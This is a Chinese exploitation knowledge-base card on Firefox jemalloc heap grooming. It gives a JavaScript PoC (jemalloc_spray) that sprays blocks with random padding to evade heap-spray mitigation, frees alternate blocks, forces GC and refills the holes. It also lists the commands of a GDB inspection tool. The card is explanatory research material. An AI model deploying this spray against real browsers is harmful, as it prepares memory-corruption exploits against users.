---
id: binary-pwn-browser-firefox-jemalloc-heap-spray-unescape-array-random-padding-gc
title: Firefox jemalloc 堆喷 jemalloc_spray：unescape 串 + 数组按目标大小类喷块（1024×320 字节 → 目标 run 512），每块随机 padding 绕堆喷缓解，隔块 delete/置 null + trigger_gc 强制 GC 造空洞后重填；配合 GDB 脚本 unmask_jemalloc 观察 jemalloc 内部
type: scenario
domain: binary
path: binary/pwn/browser
technique: firefox-jemalloc-spray-unescape-string-array-random-padding-gc
tags:
- pwn
- browser
- firefox
- jemalloc
- heap-spray
- heap-grooming
- javascript
- gc
- gdb
- unmask-jemalloc
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1433
  verified_at: '2026-12-20T17:02:38+08:00'
  notes: 已对照原文案例研究与图7/图8及原文 JS 代码核对：jemalloc_spray 逻辑、1024×320→run 512 注释与 unmask_jemalloc 命令清单一致；未在 Firefox 实测
url: /docs/binary/pwn/browser/binary-pwn-browser-firefox-jemalloc-heap-spray-unescape-array-random-padding-gc/
draft: false
kb_aliases:
- jemalloc_spray
- Firefox jemalloc 堆喷
- 随机 padding 绕堆喷缓解
- trigger_gc 强制 GC
- unmask_jemalloc
- jemalloc 堆风水 JS 脚本
- unescape 串数组喷
- Firefox 堆控制
---

## 一句话结论

原文的 Firefox 案例给出从 JavaScript 摆布 jemalloc 堆的 `jemalloc_spray(blocks, size)`：用 `unescape("%u....")` 构造 marker（`%ubeef%udead`）与 content（`%u6666...`），每块再加由 4 个随机十六进制半字节拼成的 padding（每块都不同，绕过 Firefox 的堆喷缓解），以 `block.substr(0)` 存进数组；`Math.asin(1)` 后把隔一个元素 `delete(arr[i]); arr[i] = null;` 释放，再 `trigger_gc()`（10 万个 `new Array()`）强制 GC，然后用第二组 marker（`%ubabe%ucafe`）/content（`%u7777...`）重新填充这些槽，`Math.atan2(6, 6)` 后返回数组。`run_spray()` 调 `jemalloc_spray(1024, 320)`（1024 块 × 320 字节，目标 run 512）。配套的 GDB Python 工具 `unmask_jemalloc` 用于观察 jemalloc 的 chunks/arenas/runs/bins/regions。

## 原理

- **任务**：在 Firefox 里用 JavaScript 做**受控分配与释放**，把 jemalloc 堆摆成可预测状态（给相邻 region 覆盖 / UAF 用；见关联卡）。
- **随机 padding**：Firefox 实现了对传统堆喷的缓解，所以脚本对每个已分配块用随机 padding（原文引用的堆喷缓解工作）：`rnd1..rnd4 = Math.floor(Math.random()*1000) % 16`，拼成两个 `%uXXXX` 再 `unescape`，使每块内容不同。
- **喷块构造**：`block_size = size/2`；`marker = unescape("%ubeef%udead")` 自加；`content = unescape("%u6666%u6666")` 翻倍到 `block_size/2`；padding 翻倍到 `block_size - marker.length - content.length`；`block = marker + content + padding` 翻倍到 `block_size`；`arr[i] = block.substr(0)`（substr(0) 复制一份，脱离原串）。
- **隔块释放 + 强制 GC**：`Math.asin(1)`；换第二组 marker `%ubabe%ucafe`、content `%u7777%u7777`；`for(i=0;i<blocks;i+=2){ delete(arr[i]); arr[i]=null; }`；`var ret = trigger_gc(); alert("After garbage collection: " + ret.length)`；`trigger_gc` 建 100000 个 `new Array()` 逼 GC。
- **重填**：`for(i=0;i<blocks;i+=2)` 用新的随机 padding 再构造同样结构的 block 填回；`Math.atan2(6, 6)`；`return arr`。
- **入口**：`run_spray()` → `var foo = jemalloc_spray(1024, 320); alert(foo.length);`——注释“1024 spray blocks of size 320 (target run: 512)”。
- **GDB 工具 unmask_jemalloc**（GDB Python 脚本，v0.666）：支持 Linux 32/64 位 Firefox；Mac OS X 上 Apple 的 gdb 6.x 不支持 Python、新 gdb 快照又不能加载 fat 二进制，因此配 `lipo` + `lipodebugwalk.py`（递归 lipo 并支持调试符号二进制）以及 `fetch-symbols.py` 取 Firefox 调试符号（原文图 7）。图 8 的命令：`jechunks`、`jearenas`、`jeruns [-c]`、`jebins`、`jeregions <size_class>`、`jesearch [-c] <hex>`、`jedump [filename]`、`jeparse`、`jeversion`、`jehelp`。

## 触发条件

- Firefox（原文案例为 2012 年前后带 jemalloc 的版本）中可运行攻击者 JavaScript。
- 已有可触发的堆溢出 / UAF，需要按大小类做受控分配与释放。
- 能用 `unescape`/数组/字符串对象产生目标大小类的分配（脚本里 `size=320` → 块 `block_size=160` → 目标 run 512）。

## 利用步骤

1. 确定目标大小类（如 run 512 对应的一组大小），选 `jemalloc_spray(blocks, size)` 参数（原文 1024 × 320）。
2. 第一轮：喷 blocks 块（marker+content+随机 padding），填满旧 runs 的洞/逼出新 run。
3. 隔块 `delete(arr[i]); arr[i]=null;` 造出空洞；`trigger_gc()` 强制 GC 回收。
4. 第二轮：用第二组 marker/content 重填这些空洞（victim/受控数据）。
5. 触发漏洞（溢出/UAF）让 jemalloc 把易受攻击对象放进空洞、或复用释放的槽。
6. 用 unmask_jemalloc（jechunks/jeruns/jeregions/jesearch）在 GDB 里核对堆布局。

## PoC

原文 JavaScript（已作缩写：重填块的随机 padding 构造与第一轮相同；原样逻辑见上“原理”）：

```javascript
function jemalloc_spray(blocks, size) {
  var block_size = size / 2;
  var marker = unescape("%ubeef%udead"); marker += marker;
  var content = unescape("%u6666%u6666");
  while (content.length < (block_size / 2)) content += content;
  var arr = [];
  for (i = 0; i < blocks; i++) {
    var rnd1 = Math.floor(Math.random() * 1000) % 16, rnd2 = Math.floor(Math.random() * 1000) % 16;
    var rnd3 = Math.floor(Math.random() * 1000) % 16, rnd4 = Math.floor(Math.random() * 1000) % 16;
    var rndstr = "%u" + rnd1.toString() + rnd2.toString();
    rndstr += "%u" + rnd3.toString() + rnd4.toString();
    var padding = unescape(rndstr);
    while (padding.length < block_size - marker.length - content.length) padding += padding;
    var block = marker + content + padding;
    while (block.length < block_size) block += block;
    arr[i] = block.substr(0);
  }
  Math.asin(1);
  marker = unescape("%ubabe%ucafe"); marker += marker;
  content = unescape("%u7777%u7777");
  while (content.length < (block_size / 2)) content += content;
  for (i = 0; i < blocks; i += 2) { delete(arr[i]); arr[i] = null; }
  var ret = trigger_gc();
  alert("After garbage collection: " + ret.length);
  for (i = 0; i < blocks; i += 2) { /* 同上的随机 padding + block 构造，写回 arr[i] */ arr[i] = block.substr(0); }
  Math.atan2(6, 6);
  return arr;
}
function trigger_gc() { var gc = []; for (i = 0; i < 100000; i++) gc[i] = new Array(); return gc; }
function run_spray() { var foo = jemalloc_spray(1024, 320); alert(foo.length); } // 1024 blocks of size 320 (target run: 512)
```

## 变体与关联

- [[binary-pwn-heap-jemalloc-adjacent-region-overwrite-heap-feng-shui]]：相邻 region 覆盖 + 堆风水（本脚本的用途）。
- [[binary-pwn-heap-jemalloc-run-header-corruption-malloc-previous-run]]、[[binary-pwn-heap-jemalloc-chunk-header-corruption-new-arena-overlap]]：run 头 / chunk 头损坏原语。
- [[binary-pwn-heap-jemalloc-architecture-chunk-arena-run-region-bin-internals]]：chunk/run/region/bin 结构。
- [[binary-pwn-browser-firefox-mozjemalloc-formdata-heap-grooming]]：较新 Firefox mozjemalloc 用 FormData 做任意大小分配/释放的现代堆布局案例（同为 Firefox 堆控制）。
- [[binary-pwn-heap-android-jemalloc-new-allocator-internals]]：jemalloc 5（Android）结构对照。
- 变体：padding 由 4 个随机半字节拼；`block.substr(0)` 脱离原串；隔块 delete + GC 两次触发（asin/atan2 也是触发点）；unmask_jemalloc 在 macOS 上需 lipo/lipodebugwalk.py。

## 检测与防御

- 浏览器侧：堆喷随机化缓解（原文脚本正是为绕它加随机 padding）；现代 Firefox 堆分配器与隔离策略已变化，脚本针对 2012 年 Firefox。
- 研究/分析：用 GDB+Python 脚本（unmask_jemalloc）检查 jechunks/jearenas/jeruns/jeregions 以核对堆状态；结合 ASLR/DEP 判断利用可行性。
